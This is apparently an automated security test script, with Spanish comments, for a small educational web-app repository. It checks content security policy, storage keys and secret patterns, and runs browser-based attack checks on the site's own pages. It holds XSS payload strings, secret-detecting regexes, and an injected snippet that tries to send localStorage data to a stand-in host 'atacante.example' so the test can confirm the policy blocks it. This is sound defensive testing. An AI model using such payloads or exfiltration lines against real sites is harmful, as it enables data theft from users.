"""Prueba automática de seguridad de todas las páginas del repo Sociales.

Uso (desde la carpeta del repositorio):
    pip install playwright && python -m playwright install chromium
    python3 pruebas/seguridad.py

GitHub la ejecuta sola en cada cambio (.github/workflows/seguridad.yml).

Hace dos cosas:
 1. Revisión del código sin abrirlo: política de seguridad (CSP) en cada página y con las huellas
    al día, nada cargado de otras webs, funciones peligrosas, claves de almacenamiento, secretos
    (también en el historial de git), exportaciones y archivos de terceros.
 2. Ataques reales en un Chrome sin ventana. Las páginas se abren en su dirección de verdad
    (https://carlosmera10.github.io/Sociales/...), pero los archivos salen de esta carpeta y no hay
    internet. Se deja en el navegador un token de Habitica falso y una contraseña de Vacaciones
    falsa y se comprueba que ninguna página los lee; se intenta colar código por el progreso
    guardado, por la dirección web y por las casillas de texto; se comprueba que la política
    bloquea el código metido a la fuerza y las conexiones a otros sitios, y que la página se
    oculta si otra web la mete en un marco.
Termina con código 0 si todo va bien y 1 si algo falla.
"""
import json, re, subprocess, sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from comun import (RAIZ, ORIGEN, BASE, CLAVES_AJENAS, CLAVES_PROPIAS, TOKEN_HABITICA_FALSO,  # noqa: E402
                   PASS_VACACIONES_FALSA, VIGIA, PULSAR, paginas, url, preparar, abrir_navegador)

sys.path.insert(0, str(RAIZ / 'herramientas'))
import actualizar_csp  # noqa: E402

MAL = []


def ok(nombre, cond, detalle=''):
    print(('  OK   ' if cond else '  MAL  ') + nombre + ('' if cond or not detalle else f'  ->  {detalle}'))
    if not cond:
        MAL.append(nombre)


def leer(p):
    return p.read_text(encoding='utf-8', errors='replace')


# ================================================================ 1. revisión estática
def estatica():
    print('1. Revisión del código')
    htmls = [RAIZ / n for n in paginas()]
    css = [p for p in RAIZ.glob('*.css')] + list((RAIZ / 'recursos').glob('*.css'))
    js = list(RAIZ.glob('*.js')) + list((RAIZ / 'recursos').glob('*.js'))

    # --- política de seguridad
    for f in htmls:
        s = leer(f)
        m = actualizar_csp.META.search(s)
        if not m:
            ok(f'{f.name}: tiene política de seguridad', False)
            continue
        cab = s[:m.end() + 300]
        pol = m.group(0)
        antes = s[:m.start()]
        errores = []
        if re.search(r'<(script|link|style)\b', antes, re.I):
            errores.append('hay código o estilos antes de la política')
        if "default-src 'none'" not in pol: errores.append("falta default-src 'none'")
        if re.search(r"script-src[^;]*'unsafe-(inline|eval)'", pol): errores.append('script-src permite código suelto')
        if re.search(r'https?:|\*', pol): errores.append('permite otros sitios')
        for d in ("connect-src 'none'", "object-src 'none'", "base-uri 'none'", "form-action 'none'", "frame-src 'none'"):
            if d not in pol: errores.append('falta ' + d)
        if '<script src="recursos/antimarco.js"></script>' not in cab: errores.append('falta la protección contra marcos')
        if '<meta name="referrer" content="no-referrer">' not in cab: errores.append('falta referrer no-referrer')
        ok(f'{f.name}: política de seguridad correcta', not errores, '; '.join(errores))
    r = subprocess.run([sys.executable, str(RAIZ / 'herramientas' / 'actualizar_csp.py'), '--comprobar'],
                       capture_output=True, text=True)
    ok('huellas SHA-256 de la política al día (herramientas/actualizar_csp.py)', r.returncode == 0, r.stdout.strip()[:300])

    # --- nada cargado de otras webs
    fuera = []
    for f in htmls:
        s = leer(f)
        for m in re.finditer(r'<(script|link|img|iframe|source|audio|video|embed|object)\b[^>]*\b(src|href)\s*=\s*["\']?\s*(https?:)?//', s, re.I):
            fuera.append(f'{f.name}: {m.group(0)[:60]}')
        for m in re.finditer(r'<a\b[^>]*href="https?://[^"]*"[^>]*>', s, re.I):
            t = m.group(0)
            if 'target="_blank"' in t and not ('noopener' in t and 'noreferrer' in t):
                fuera.append(f'{f.name}: enlace externo sin noopener noreferrer')
    for f in htmls + css:
        for m in re.finditer(r'(@import\s+url\(|url\()\s*[\'"]?\s*(https?:)?//', leer(f), re.I):
            fuera.append(f'{f.name}: {m.group(0)}')
    ok('nada se carga de otras webs (scripts, estilos, fuentes, imágenes)', not fuera, '; '.join(fuera[:5]))

    # --- funciones peligrosas y lecturas de la dirección web
    peligro = re.compile(r'\beval\s*\(|new\s+Function\s*\(|document\.write\s*\(|set(Timeout|Interval)\s*\(\s*[\'"`]|'
                         r'insertAdjacentHTML|outerHTML\s*=|createContextualFragment|javascript:', re.I)
    malas = [f'{f.name}: {m.group(0)}' for f in htmls + js for m in peligro.finditer(leer(f))]
    ok('sin funciones peligrosas (eval, document.write, javascript:...)', not malas, '; '.join(malas[:5]))
    url_lee = re.compile(r'location\.(search|hash)|URLSearchParams|document\.referrer|window\.name|postMessage|'
                         r"addEventListener\(\s*['\"]message")
    malas = [f'{f.name}: {m.group(0)}' for f in htmls + js for m in url_lee.finditer(leer(f))]
    ok('ninguna página lee datos de la dirección web ni de otras ventanas', not malas, '; '.join(malas[:5]))
    malas = [f'{f.name}: {m.group(0)}' for f in htmls + js
             for m in re.finditer(r'\bon[a-z]+\s*=\s*"[^"]*\$\{', leer(f))]
    ok('ningún onclick="..." se construye con datos', not malas, '; '.join(malas[:5]))

    # --- almacenamiento: solo claves propias, sin recorrer las de otras apps
    usadas, raras = set(), []
    for f in htmls + js:
        s = leer(f)
        consts = dict(re.findall(r'(?:const|let|var)\s+([A-Za-z_]\w*)\s*=\s*[\'"]([^\'"]+)[\'"]', s))
        for m in re.finditer(r'(localStorage|sessionStorage)\.(getItem|setItem|removeItem)\(\s*([^,)]+)', s):
            arg = m.group(3).strip()
            clave = arg.strip('\'"') if arg[0] in '\'"' else consts.get(arg)
            usadas.add(clave) if clave else raras.append(f'{f.name}: clave calculada {arg}')
        for m in re.finditer(r'(localStorage|sessionStorage)\s*(\[|\.(key|length|clear)\b)|'
                             r'Object\.(keys|entries|values)\(\s*(localStorage|sessionStorage)|in\s+(localStorage|sessionStorage)|'
                             r'indexedDB|caches\.|document\.cookie', s):
            raras.append(f'{f.name}: {m.group(0)}')
    ajenas = usadas - CLAVES_PROPIAS
    ok('solo usa sus propias claves de almacenamiento', not ajenas and not raras,
       '; '.join(sorted(ajenas)) + '; '.join(raras[:5]))
    ok('no usa claves de otras apps (habitos_..., vacaciones_...)', not (usadas & set(CLAVES_AJENAS)))

    # --- service worker y exportaciones
    sw = [f.name for f in htmls + js if 'serviceWorker' in leer(f)]
    ok('sin service worker (no guarda nada en la caché compartida)', not sw or (RAIZ / 'sw.js').exists(), ', '.join(sw))
    if (RAIZ / 'sw.js').exists():
        s = leer(RAIZ / 'sw.js')
        ok('service worker con caché propia (sociales-...)', re.search(r"['\"]sociales-v\d+['\"]", s) is not None)
    exporta = [f.name for f in htmls + js if re.search(r'text/csv|\.csv\b|\.xlsx\b|application/vnd\.ms-excel', leer(f))]
    protegidas = [n for n in exporta if 'celdaSegura' in leer(RAIZ / n)]
    ok('exportaciones a CSV/Excel protegidas contra fórmulas (o no hay ninguna)', set(exporta) == set(protegidas), ', '.join(exporta))

    # --- archivos de terceros: solo los revisados
    terceros = sorted(str(p.relative_to(RAIZ)) for p in (RAIZ / 'recursos').rglob('*') if p.is_file())
    js_terceros = [t for t in terceros if t.endswith('.js') and t != 'recursos/antimarco.js']
    ok('en recursos/ no hay código de terceros (solo estilos y fuentes)', not js_terceros, ', '.join(js_terceros))
    fa = leer(RAIZ / 'recursos/fontawesome/css/all.min.css')
    ok('Font Awesome local es la versión 6.4.0 revisada', 'Font Awesome Free 6.4.0' in fa)

    # --- secretos, también en el historial de git
    patron = re.compile(r'gh[pousr]_[A-Za-z0-9]{30,}|github_pat_[A-Za-z0-9_]{30,}|AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|'
                        r'sk-[A-Za-z0-9]{32,}|xox[abpr]-[A-Za-z0-9-]{10,}|-----BEGIN [A-Z ]*PRIVATE KEY-----')
    actuales = [str(p.relative_to(RAIZ)) for p in RAIZ.rglob('*') if p.is_file() and '.git' not in p.parts
                and p.suffix in ('.html', '.js', '.css', '.py', '.yml', '.md', '.json', '.txt') and patron.search(leer(p))]
    ok('sin secretos en los archivos', not actuales, ', '.join(actuales))
    try:
        hist = subprocess.run(['git', '-C', str(RAIZ), 'log', '--all', '-p', '--no-color'], capture_output=True,
                              text=True, errors='replace', timeout=120)
        superficial = subprocess.run(['git', '-C', str(RAIZ), 'rev-parse', '--is-shallow-repository'],
                                     capture_output=True, text=True).stdout.strip() == 'true'
        hallados = sorted({m.group(0)[:12] + '…' for m in patron.finditer(hist.stdout)})
        ok('sin secretos en el historial de git' + (' (historial incompleto)' if superficial else ''), not hallados,
           ', '.join(hallados))
    except Exception as e:  # sin git: no es un fallo de la app
        print('  --   historial de git no disponible:', e)


# ================================================================ 2. ataques en el navegador
CARGA = '<img src=x onerror="window.__pwned=1">'
CARGA_SCRIPT = '</span><script>window.__pwned=1</script>'

PLANTAR = r"""
(() => {
  if (location.origin !== %(origen)s) return;
  const ajenas = %(ajenas)s;
  for (const k in ajenas) localStorage.setItem(k, ajenas[k]);
  const extra = %(extra)s;
  for (const k in extra) localStorage.setItem(k, extra[k]);
})();
""" + VIGIA


def progreso_envenenado(nota_valida):
    """Progreso guardado con código metido en cada campo que se pinta en pantalla.
    Con nota_valida=True la nota es un número, para que la página llegue a pintar el resto
    de campos; con False todo es basura, para comprobar que la página no se rompe."""
    ses = [{'fecha': CARGA, 'modo': CARGA, 'direction': CARGA, 'mood': CARGA, 'quizMode': CARGA,
            'correct': CARGA, 'total': CARGA_SCRIPT, 'score10': 7 if nota_valida else CARGA}]
    tabla = {'__proto__': {'x': 1}, CARGA: {'correctas': CARGA, 'total': CARGA}}
    hijo = {'porBloque': tabla, 'porTiempo': tabla, 'porItem': {CARGA: {'c': CARGA, 't': CARGA}}, 'sesiones': ses}
    # con la nota válida, formato actual; si no, formato antiguo (otros nombres de perfil), para
    # comprobar también que el paso al formato nuevo no deja pasar nada
    p = json.dumps({'nino': hijo, 'nina': hijo} if nota_valida else {'perfil_a': hijo, 'perfil_b': hijo})
    verbos = json.dumps([{'infinitive': CARGA, 'past': CARGA, 'participle': CARGA, 'meaning': CARGA, 'emoji': CARGA}])
    return {'verbs_words_6_progreso': p, 'viajapalabras_progreso': p, 'cronoverbo_progreso': p,
            'irregularVerbs_progress': verbos}


def contexto(nav, sin_politica=False, extra=None):
    ctx = nav.new_context(viewport={'width': 390, 'height': 844}, bypass_csp=sin_politica)
    externos = []
    preparar(ctx, externos)
    ctx.add_init_script(PLANTAR % {'origen': json.dumps(ORIGEN), 'ajenas': json.dumps(CLAVES_AJENAS),
                                   'extra': json.dumps(extra or {})})
    return ctx, externos


def abrir(ctx, direccion):
    pg = ctx.new_page()
    errores = []
    pg.on('pageerror', lambda e: errores.append(str(e)[:120]))
    pg.on('dialog', lambda d: d.dismiss())
    pg.goto(direccion, wait_until='load')
    pg.wait_for_timeout(150)
    return pg, errores


def pulsar(pg):
    try:
        pg.evaluate(PULSAR, 300)
    except Exception:
        pass
    pg.wait_for_timeout(200)


def estado(pg):
    try:
        return pg.evaluate('''() => ({
            pwned: window.__pwned === 1,
            leidas: (window.__leidas || []).slice(),
            csp: window.__csp || [],
            texto: document.documentElement.outerHTML,
            // código colado como HTML de verdad (no como texto): elementos con onerror o scripts metidos
            colado: [...document.querySelectorAll('[onerror], script:not([src])')]
                      .some(e => (e.getAttribute('onerror') || e.textContent).includes('__pwned')),
            ajenas: [localStorage.getItem('habitos_v1_hab'), localStorage.getItem('vacaciones_v1_sync')],
        })''')
    except Exception:
        return None


def ataques():
    from playwright.sync_api import sync_playwright
    print('2. Ataques en el navegador')
    with sync_playwright() as p:
        nav = abrir_navegador(p)

        # 2a. Datos de otras apps: ninguna página los lee, los muestra, los envía ni los cambia.
        for n in paginas():
            ctx, externos = contexto(nav)
            pg, errores = abrir(ctx, url(n))
            pulsar(pg)
            st = estado(pg) or {}
            leidas_ajenas = [k for k in st.get('leidas', []) if k not in CLAVES_PROPIAS]
            texto = st.get('texto', '')
            filtrado = TOKEN_HABITICA_FALSO in texto or PASS_VACACIONES_FALSA in texto or \
                any(TOKEN_HABITICA_FALSO in u or PASS_VACACIONES_FALSA in u for u in externos)
            intactas = st.get('ajenas') == list(CLAVES_AJENAS.values())
            ok(f'{n}: no lee el token de Habitica ni la contraseña de Vacaciones falsos',
               not leidas_ajenas and not filtrado and intactas, f'leídas={leidas_ajenas} intactas={intactas}')
            ok(f'{n}: no se conecta a otros sitios', not externos, ', '.join(externos[:3]))
            ctx.close()

        # 2b. Progreso guardado con código: se prueba SIN la política, para comprobar que la
        #     limpieza de datos funciona por sí sola (la política es una segunda barrera).
        for n, nota_valida in [(n, v) for n in ('ingles_verbos_vocabulario_6.html', 'ingles_vocabulario_esencial.html',
                                                 'lengua_app_conjugaciones.html', 'ingles_tarjetas_verbos.html')
                                for v in (True, False)]:
            ctx, _ = contexto(nav, sin_politica=True, extra=progreso_envenenado(nota_valida))
            pg, errores = abrir(ctx, url(n))
            for sel in ('#btn-go-progress', '[data-child="nina"]:visible', '[data-child="nino"]:visible', '#review-btn'):
                try:
                    if pg.locator(sel).count() and pg.locator(sel).first.is_visible():
                        pg.locator(sel).first.click(timeout=1000)
                        pg.wait_for_timeout(100)
                except Exception:
                    pass
            pulsar(pg)
            st = estado(pg) or {}
            colado = st.get('colado')
            if nota_valida:
                ok(f'{n}: el progreso guardado con código no se ejecuta ni se pinta como HTML',
                   not st.get('pwned') and not colado, f'ejecutado={st.get("pwned")} pintado={colado}')
            else:
                ok(f'{n}: abre sin errores aunque el progreso guardado esté manipulado', not errores, '; '.join(errores[:2]))
            ctx.close()

        # 2c. La dirección web: parámetros y # con código no hacen nada.
        for n in paginas():
            ctx, _ = contexto(nav)
            pg, _ = abrir(ctx, url(n) + '?q=' + CARGA + '&x=%3Cscript%3Ewindow.__pwned=1%3C/script%3E#' + CARGA)
            pulsar(pg)
            st = estado(pg) or {}
            ok(f'{n}: la dirección web con código no se ejecuta', not st.get('pwned'))
            ctx.close()

        # 2d. Casillas de texto: lo que escribe el usuario se trata como texto (sin la política).
        for n in paginas():
            ctx, _ = contexto(nav, sin_politica=True)
            pg, errores = abrir(ctx, url(n))
            cajas = pg.locator('input[type=text]:visible, input:not([type]):visible, textarea:visible, input[type=number]:visible')
            if not cajas.count():
                ctx.close()
                continue
            for i in range(cajas.count()):
                try:
                    cajas.nth(i).fill(CARGA if cajas.nth(i).get_attribute('type') != 'number' else '1', timeout=500)
                except Exception:
                    pass
            pulsar(pg)
            st = estado(pg) or {}
            ok(f'{n}: lo escrito en las casillas no se ejecuta', not st.get('pwned'))
            ctx.close()

        # 2e. La política es una segunda barrera: aunque alguien lograra meter HTML en la página,
        #     no se ejecuta, no carga código de fuera y no puede enviar nada a otra web.
        for n in paginas():
            ctx, externos = contexto(nav)
            pg, _ = abrir(ctx, url(n))
            pg.evaluate('''() => {
                const d = document.createElement('div');
                d.innerHTML = '<img src="x" onerror="window.__pwned=1"><a id="ataque" href="#" onclick="window.__pwned=1">x</a>';
                document.body.appendChild(d);
                document.getElementById('ataque').click();
                const s = document.createElement('script'); s.textContent = 'window.__pwned=1'; document.body.appendChild(s);
                const s2 = document.createElement('script'); s2.src = 'https://atacante.example/robar.js'; document.body.appendChild(s2);
                const i = document.createElement('img'); i.src = 'https://atacante.example/p.gif?d=' + encodeURIComponent(localStorage.getItem('habitos_v1_hab')); document.body.appendChild(i);
                try { fetch('https://atacante.example/robar', {method: 'POST', body: 'x'}).catch(() => {}); } catch (e) {}
                const f = document.createElement('form'); f.action = 'https://atacante.example/'; f.method = 'post'; document.body.appendChild(f);
                try { f.submit(); } catch (e) {}
            }''')
            pg.wait_for_timeout(400)
            st = estado(pg) or {}
            ok(f'{n}: la política bloquea código metido a la fuerza y envíos a otras webs',
               not st.get('pwned') and not externos and len(st.get('csp', [])) >= 3,
               f'ejecutado={st.get("pwned")} salidas={externos[:2]} bloqueos={len(st.get("csp", []))}')
            ctx.close()

        # 2f. Protección contra marcos: otra web no puede mostrar las páginas dentro de la suya.
        ctx = nav.new_context()
        externos = []

        def atacante(route):
            if route.request.url.startswith('https://atacante.example/'):
                return route.fulfill(status=200, content_type='text/html',
                                     body=f'<iframe id="m" src="{BASE}index.html" width="400" height="400"></iframe>')
            return route.fallback()
        preparar(ctx, externos)
        ctx.route('https://atacante.example/**', atacante)
        pg = ctx.new_page()
        pg.goto('https://atacante.example/', wait_until='load')
        pg.wait_for_timeout(500)
        marco = pg.frame_locator('#m')
        oculto = marco.locator('html').evaluate("e => getComputedStyle(e).display") == 'none'
        ok('dentro de un marco de otra web, la página se oculta', oculto)
        ctx.close()
        ctx = nav.new_context()
        preparar(ctx, [])
        ctx.route(ORIGEN + '/marco-propio.html', lambda r: r.fulfill(
            status=200, content_type='text/html',
            body=f'<iframe id="m" src="{BASE}naturales_celula.html" width="400" height="400"></iframe>'))
        pg = ctx.new_page()
        pg.goto(ORIGEN + '/marco-propio.html', wait_until='load')
        pg.wait_for_timeout(500)
        visible = pg.frame_locator('#m').locator('html').evaluate("e => getComputedStyle(e).display") != 'none'
        ok('dentro de una página del propio dominio, se sigue viendo', visible)
        ctx.close()
        nav.close()


def main():
    estatica()
    if '--solo-estatica' not in sys.argv:
        ataques()
    print()
    if MAL:
        print(f'FALLAN {len(MAL)} comprobaciones')
        return 1
    print('Todo bien')
    return 0


if __name__ == '__main__':
    sys.exit(main())
